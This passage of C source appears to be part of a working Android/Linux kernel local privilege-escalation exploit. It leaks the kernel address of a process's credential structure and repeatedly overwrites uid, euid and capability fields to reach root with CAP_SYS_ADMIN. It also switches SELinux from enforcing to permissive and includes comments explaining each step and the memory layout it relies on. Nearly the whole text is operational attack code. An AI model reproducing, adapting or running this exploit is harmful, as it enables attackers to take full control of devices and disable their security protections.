        logf("[diag] base target=%#llx paranoid=%d cpu_max=%d\n",
             target, p0, c0);
        for (int attempt = 0; attempt < 6; attempt++) {
            struct plant_res r;
            int p1, c1;

            memset(&r, 0, sizeof(r));
            logf("[diag] plant attempt %d/6\n", attempt + 1);
            run_plant(target, 1, &r, raw, evs);
            p1 = read_int_file(pp);
            c1 = read_int_file(pc);
            logf("[diag] after plant: hit=%d held=%u paranoid=%d cpu_max=%d\n",
                 r.ok, g_held, p1, c1);
            if ((p1 != p0 && p1 >= 0) || (c1 != c0 && c1 >= 0)) {
                logf("[+] DIAG_IMAGE_WRITE_OK paranoid %d->%d cpu_max %d->%d\n",
                     p0, p1, c0, c1);
                if (g_held)
                    park_forever("diag ok with held zombies");
                return 0;
            }
        }
        logf("[-] DIAG_IMAGE_WRITE_FAILED\n");
        if (g_held)
            park_forever("diag failed with held zombies");
        return 1;
    }

    if (se_mode) {
        int before = read_enforce();
        int rc;

        logf("[+] selinux enforce before=%d\n", before);
        rc = zero_selinux(raw, evs);
        logf("[+] selinux enforce after=%d\n", read_enforce());
        if (!rc && read_enforce() == 0) {
            logf("[+] SELINUX_PERMISSIVE_OK\n");
            /*
             * Do this even if a miss already holds a zombie: the device
             * has to be rebooted afterwards either way, and leaving
             * initialized=0 makes SELinux look "disabled" (context
             * queries fail) rather than permissive.
             */
            (void)restore_initialized(raw, evs);
        }
        if (g_held)
            park_forever("selinux mode finished with a held failed-plant zombie");
        return rc ? 1 : 0;
    }

    if (ids_mode) {
        /* Timer slab identity. */
        trace_start();
        for (int i = 0; i < 1024; i++) {
            struct sigevent ev;
            timer_t t;

            memset(&ev, 0, sizeof(ev));
            ev.sigev_notify = SIGEV_NONE;
            if (timer_create(CLOCK_THREAD_CPUTIME_ID, &ev, &t))
                break;
        }
        usleep(3000);
        trace_stop();
        long n = read_cpu(g_cpu, raw, 48u << 20);
        int c = n > 0 ? parse_events(raw, (size_t)n, evs, 400000) : 0;
        int nt = 0;

        for (int i = 0; i < c; i++)
            if (evs[i].type == g_ev_kmem_alloc &&
                evs[i].pid == (int)getpid() &&
                evs[i].req == TIMER_ALLOC && evs[i].alloc == TIMER_ALLOC) {
                if (nt == 0)
                    logf("[ids] timer site=%#llx low21=%#x req=%llu alloc=%llu\n",
                         evs[i].site, (unsigned)(evs[i].site & 0x1fffff),
                         evs[i].req, evs[i].alloc);
                nt++;
            }
        logf("[ids] timer allocs=%d node_off=%#llx slab_order=1 (8K, 31 obj)\n",
             nt, NODE_OFF);
        if (nt > 0) {
            unsigned long long slab = evs[0].ptr & ~0x1fffULL;
            int own = 0;

            for (int i = 0; i < c; i++)
                if (evs[i].type == g_ev_kmem_alloc &&
                    evs[i].pid == (int)getpid() &&
                    evs[i].req == TIMER_ALLOC &&
                    (evs[i].ptr & ~0x1fffULL) == slab)
                    own++;
            logf("[ids] first_slab=%#llx own=%d\n", slab, own);
        }

        /* Cred slab identity via exec + setuid. */
        pid_t C = -1;
        int go_fd = -1, st_fd = -1;
        unsigned long long R = leak_cred(raw, evs, &C, &go_fd, &st_fd, 0, NULL);

        if (R) {
            logf("[ids] cred=%#llx target=%#llx cred_req=%#llx cred_alloc=%#llx "
                 "cred_low21=%#x\n",
                 R, R + CRED_UID_OFF, CRED_REQ, CRED_ALLOC, g_cred_low21);
            close(go_fd);
            close(st_fd);
            kill(C, SIGKILL);
            waitpid(C, NULL, 0);
        } else {
            logf("[-] ids: cred leak failed\n");
        }
        logf("[ids] done\n");
        return 0;
    }

    prefill_timers(PREFILL_TIMERS);

    pid_t C = -1;
    int go_fd = -1, st_fd = -1;
    unsigned long long R = leak_cred(raw, evs, &C, &go_fd, &st_fd, shell_mode, root_cmd);

    if (!R) {
        logf("[-] cred leak failed\n");
        return 1;
    }
    logf("[+] child=%d cred=%#llx target=%#llx\n", C, R, R + CRED_UID_OFF);
    if (leak_only) {
        close(go_fd);
        close(st_fd);
        kill(C, SIGKILL);
        waitpid(C, NULL, 0);
        logf("[+] leak-only run complete\n");
        return 0;
    }

    ensure_pool();
    ensure_raw();

    struct plant_res r;

    memset(&r, 0, sizeof(r));
    for (int a = 0; a < 10 && !r.ok; a++) {
        logf("[+] plant attempt %d/10 (cred target=%#llx)\n", a + 1,
             R + cred_delta);
        run_plant(R + cred_delta, 1, &r, raw, evs);
    }
    if (!r.ok)
        park_forever("no successful plant");

    /*
     * The first write only clears uid/gid; the effective ids stay at the
     * launching shell's 2000.  A root task with uid != euid is
     * non-dumpable, and /proc is mounted hidepid=invisible, so magiskd
     * gets ENOENT opening /proc/<su client>/cwd and aborts.  Clear
     * euid/egid as well.  At exec cap_bprm_creds_from_file() then sets
     * suid/sgid/fsuid/fsgid from euid/egid, so the whole credential is 0
     * and the client is visible to the daemon.
     */
    memset(&r, 0, sizeof(r));
    g_plant_pc = 0;
    for (int a = 0; a < 10 && !r.ok; a++) {
        logf("[+] plant attempt %d/10 (cred euid/egid target=%#llx)\n",
             a + 1, R + 20);
        run_plant(R + 20, 2, &r, raw, evs);
    }
    if (!r.ok)
        park_forever("no successful euid/egid plant");

    if (cap_mode) {
        unsigned long long saved_pc = g_plant_pc;
        unsigned long long X = 0;
        int sb_ok = 0, bset_ok = 0, inh_ok = 0, inh2_ok = 0;
        int perm_ok = 0, amb_ok = 0;

        /*
         * cred layout (verified against the disassembly): securebits @36,
         * cap_inheritable @40, cap_permitted @48, cap_effective @56,
         * cap_bset @64, cap_ambient @72.  The shell runs with
         * SECURE_NOROOT set, so a plain root exec yields no capabilities.
         *
         * Two independent ways to make an exec'd child privileged:
         *   a) clear securebits bit 0 (SECURE_NOROOT).  Then
         *      handle_privileged_root() computes
         *        cap_permitted = cap_bset | cap_inheritable
         *      with effective=true, so inheritable carries the bits.
         *   b) sans securebits, set cap_permitted = cap_inheritable =
         *      cap_ambient = X.  Then cap_effective' = cap_ambient = X.
         * Do both and the child is privileged either way.  The ambient
         * invariant (ambient subset permitted & inheritable) must hold at
         * exec time, so ambient is only written after permitted landed.
         *
         * X is chosen inside the slab we just reclaimed: base+0x1fe7
         * keeps rb_erase's parent+8 / parent+16 side effects inside that
         * same 8 KB buffer, while bits >=13 (which the 0x1fe7 delta cannot
         * reach) come from the 8 KB-aligned slab base.  We need bit 18
         * (CAP_SYS_CHROOT) AND bit 21 (CAP_SYS_ADMIN): mntns_install()
         * checks ns_capable(user_ns, CAP_SYS_CHROOT) and
         * ns_capable(mnt_ns->user_ns, CAP_SYS_ADMIN) before allowing
         * setns(CLONE_NEWNS).  Bit 19 (CAP_SYS_PTRACE) is kept for the
         * hidepid=invisible /proc reads.
         */
        g_pc_delta_mode = 0;

        /* (1) 8-byte NULL store at cred+36 clears securebits (+pI low word). */
        g_plant_pc = 0;
        for (int a = 0; a < 16 && !sb_ok; a++) {
            struct plant_res s;

            memset(&s, 0, sizeof(s));
            logf("[+] caps securebits attempt %d (cred+36)\n", a + 1);
            run_plant(R + 36, 2, &s, raw, evs);
            sb_ok = s.ok;
        }
        logf("[+] caps securebits %s\n", sb_ok ? "OK" : "FAILED");
        dump_child_caps("after-sb", C);

        /*
         * For the rb_right variant, clear cap_bset at cred+64 first.  The
         * permitted write at cred+48 is followed by rb_next() reading
         * target+16 == cred+64; leaving 0xc0 there would make rb_next()
         * dereference 0xd0.  bset 0xc0 is a subset of X (X & 0xc0 == 0xc0),
         * so clearing it does not change the resulting permitted set:
         * handle_privileged_root() computes cap_bset | cap_inheritable.
         */
        if (g_rchild_opt) {
            g_plant_pc = 0;
            for (int a = 0; a < 16 && !bset_ok; a++) {
                struct plant_res s;

                memset(&s, 0, sizeof(s));
                logf("[+] caps bset attempt %d (cred+64)\n", a + 1);
                run_plant(R + 64, 5, &s, raw, evs);
                bset_ok = s.ok;
            }
            logf("[+] caps bset %s\n", bset_ok ? "OK" : "FAILED");
            dump_child_caps("after-bset", C);
        }

        /* (2) Acquire a held slab whose base carries bits 18, 19 and 21
         *     (CAP_SYS_CHROOT, CAP_SYS_PTRACE, CAP_SYS_ADMIN).  This scratch
         *     plant targets cred+40 and leaves a placeholder there; the value
         *     is overwritten in (3).  The plant's slab stays queued in the
         *     socket spray, so X remains mapped for later plants.  Successful
         *     plants that miss the bit pattern are reaped, so extra attempts
         *     cost no held zombies. */
        int rchild_saved = g_rchild_opt;

        g_rb_right = 0; /* scratch only needs a hit; keep the proven path */
        for (int a = 0; a < 48 && !inh_ok; a++) {
            struct plant_res s;
            unsigned long long base;

            memset(&s, 0, sizeof(s));
            g_pc_delta_mode = 1;
            g_pc_delta = 0x1fe7ULL;
            logf("[+] caps scratch attempt %d (cred+40)\n", a + 1);
            run_plant(R + 40, 3, &s, raw, evs);
            g_pc_delta_mode = 0;
            if (!s.ok)
                continue;
            base = s.V & ~0x1fffULL;
            logf("[+] caps scratch node=%#llx base=%#llx mask=%#llx "
                 "b18=%d b19=%d b21=%d\n",
                 s.V + NODE_OFF, base, base + 0x1fe7ULL,
                 (int)((base >> 18) & 1), (int)((base >> 19) & 1),
                 (int)((base >> 21) & 1));
            /*
             * bit 18 = CAP_SYS_CHROOT, bit 21 = CAP_SYS_ADMIN (both are
             * required by mntns_install()), bit 19 = CAP_SYS_PTRACE
             * (magiskd reads /proc/<app>/cwd under hidepid=invisible).
             */
            if (((base >> 18) & 1ULL) && ((base >> 19) & 1ULL) &&
                ((base >> 21) & 1ULL)) {
                X = base + 0x1fe7ULL;
                inh_ok = 1;
            }
        }
        logf("[+] caps scratch %s X=%#llx\n", inh_ok ? "OK" : "FAILED", X);
        g_rb_right = rchild_saved;

        /* (3) With X held, write all three sets in NON-delta mode.  Reusing
         *     the same X makes cap_inheritable, cap_permitted and
         *     cap_ambient identical, so the ambient invariant (ambient
         *     subset of permitted & inheritable) holds and exec is allowed.
         *     A delta-mode plant stores the target address instead of X;
         *     the normal non-delta path stores X with the low rb_node
         *     colour bits cleared.  With `rchild` the right-child branch
         *     keeps those bits (bit 0 = CAP_CHOWN), and ambient can be
         *     skipped because cleared securebits makes the root-exec path
         *     use cap_bset | cap_inheritable. */
        if (inh_ok) {
            g_pc_delta_mode = 0;
            g_plant_pc = X;
            for (int a = 0; a < 10 && !inh2_ok; a++) {
                struct plant_res s;

                memset(&s, 0, sizeof(s));
                logf("[+] caps inh attempt %d (cred+40)\n", a + 1);
                run_plant(R + 40, 6, &s, raw, evs);
                inh2_ok = s.ok;
            }
            dump_child_caps("after-inh", C);
            for (int a = 0; a < 10 && !perm_ok; a++) {
                struct plant_res s;

                memset(&s, 0, sizeof(s));
                logf("[+] caps permitted attempt %d (cred+48)\n", a + 1);
                run_plant(R + 48, 7, &s, raw, evs);
                perm_ok = s.ok;
            }
            dump_child_caps("after-perm", C);
            if (!rchild_saved) {
                for (int a = 0; a < 10 && !amb_ok; a++) {
                    struct plant_res s;

                    memset(&s, 0, sizeof(s));
                    logf("[+] caps ambient attempt %d (cred+72)\n", a + 1);
                    run_plant(R + 72, 8, &s, raw, evs);
                    amb_ok = s.ok;
                }
            } else {
                /* securebits == 0 -> exec uses cap_bset | cap_inheritable. */
                amb_ok = 1;
            }
            dump_child_caps("after-amb", C);
        }

        g_rb_right = 0;
        g_plant_pc = saved_pc;
        logf("[+] caps setup sb=%d bset=%d scratch=%d inh=%d perm=%d "
             "amb=%d X=%#llx\n",
             sb_ok, bset_ok, inh_ok, inh2_ok, perm_ok, amb_ok, X);
    }

    /*
     * Best-effort second write: clear selinux_state.enforcing.  The same
     * 8-byte word also holds checkreqprot/initialized/policycap[0..4], so
     * immediately follow it with a 0x01 write at state+2 to mark the
     * policy initialized again (enforcing stays 0).  The policy/avc
     * pointers at offset >=16 are never touched.
     */
    if (g_slide && (!cred_only || cap_mode) && read_enforce() != 0) {
        logf("[+] clearing SELinux enforcing flag\n");
        if (zero_selinux(raw, evs) == 0) {
            logf("[+] SELINUX_PERMISSIVE_OK\n");
            (void)restore_initialized(raw, evs);
        }
        logf("[+] selinux enforce now=%d\n", read_enforce());
    } else if (g_slide && (!cred_only || cap_mode) && read_enforce() == 0 &&
               !selinux_initialized_probe()) {
        /* Already permissive (e.g. a prior se run): just re-mark initialized. */
        (void)restore_initialized(raw, evs);
    }

    /*
     * Ground truth: read the child's cred directly from /proc before waking
     * it.  This is independent of setuid()/execve() and shows whether the
     * planted writes actually landed in the cred.
     */
    {
        char path[64], b[8192];
        int f;

        snprintf(path, sizeof(path), "/proc/%d/status", (int)C);
        f = open(path, O_RDONLY);
        if (f >= 0) {
            ssize_t n = read(f, b, sizeof(b) - 1);

            close(f);
            if (n > 0) {
                char *p = b;

                b[n] = 0;
                while (p && *p) {
                    char *nl = strchr(p, '\n');

                    if (nl)
                        *nl = 0;
                    if (!strncmp(p, "Cap", 3))
                        logf("[cred-now] %s\n", p);
                    p = nl ? nl + 1 : NULL;
                }
            }
        }
    }

    logf("[+] cred write landed, waking child\n");

    if (write(go_fd, "A", 1) != 1)
        logf("[!] child wake write failed\n");
    close(go_fd);

    {
        struct child_report rep;
        struct pollfd pf = { .fd = st_fd, .events = POLLIN };
        ssize_t rn = -1;

        if (poll(&pf, 1, 10000) > 0)
            rn = read(st_fd, &rep, sizeof(rep));
        close(st_fd);
        if (rn == (ssize_t)sizeof(rep) && rep.magic == CHILD_MAGIC) {
            logf("[+] child report uid=%d euid=%d setuid(0)=%d errno=%d "
                 "resuid=%d/%d/%d\n",
                 rep.uid, rep.euid, rep.setuid_ret, rep.setuid_errno,
                 rep.ruid, rep.reuid, rep.rsuid);
            if (rep.setuid_ret != 0 || rep.reuid != 0)
                logf("[!] child did not reach euid 0\n");
        } else {
            logf("[!] child report missing (n=%zd)\n", rn);
        }
    }

    {
        int st = 0;

        if (waitpid(C, &st, 0) == C)
            logf("[+] child exit status=%#x\n", st);
    }
    if (g_held)
        park_forever("root shell finished; failed-plant zombies are held");
    logf("[+] done\n");
    return 0;
}

int main(int argc, char **argv)
{
    (void)signal(SIGPIPE, SIG_IGN);
    /*
     * A parked run deliberately holds a failed-plant zombie.  Ignore the
     * terminal hangup/termination an adb shell sends on teardown so parking
     * actually keeps the zombie from being reaped; reboot is the safe exit.
     */
    (void)signal(SIGHUP, SIG_IGN);
    (void)signal(SIGTERM, SIG_IGN);
    (void)signal(SIGCHLD, SIG_DFL);
    /* Empty argv is the exec target used by the victim and the cred child. */
    if (argc > 0 && argv[0] && argv[0][0] == '\0')
        _exit(42);
    if (argc > 1 && argv[1] && !strcmp(argv[1], "wait"))
        return worker_main(argc, argv);
    return worker_main(argc, argv);
}
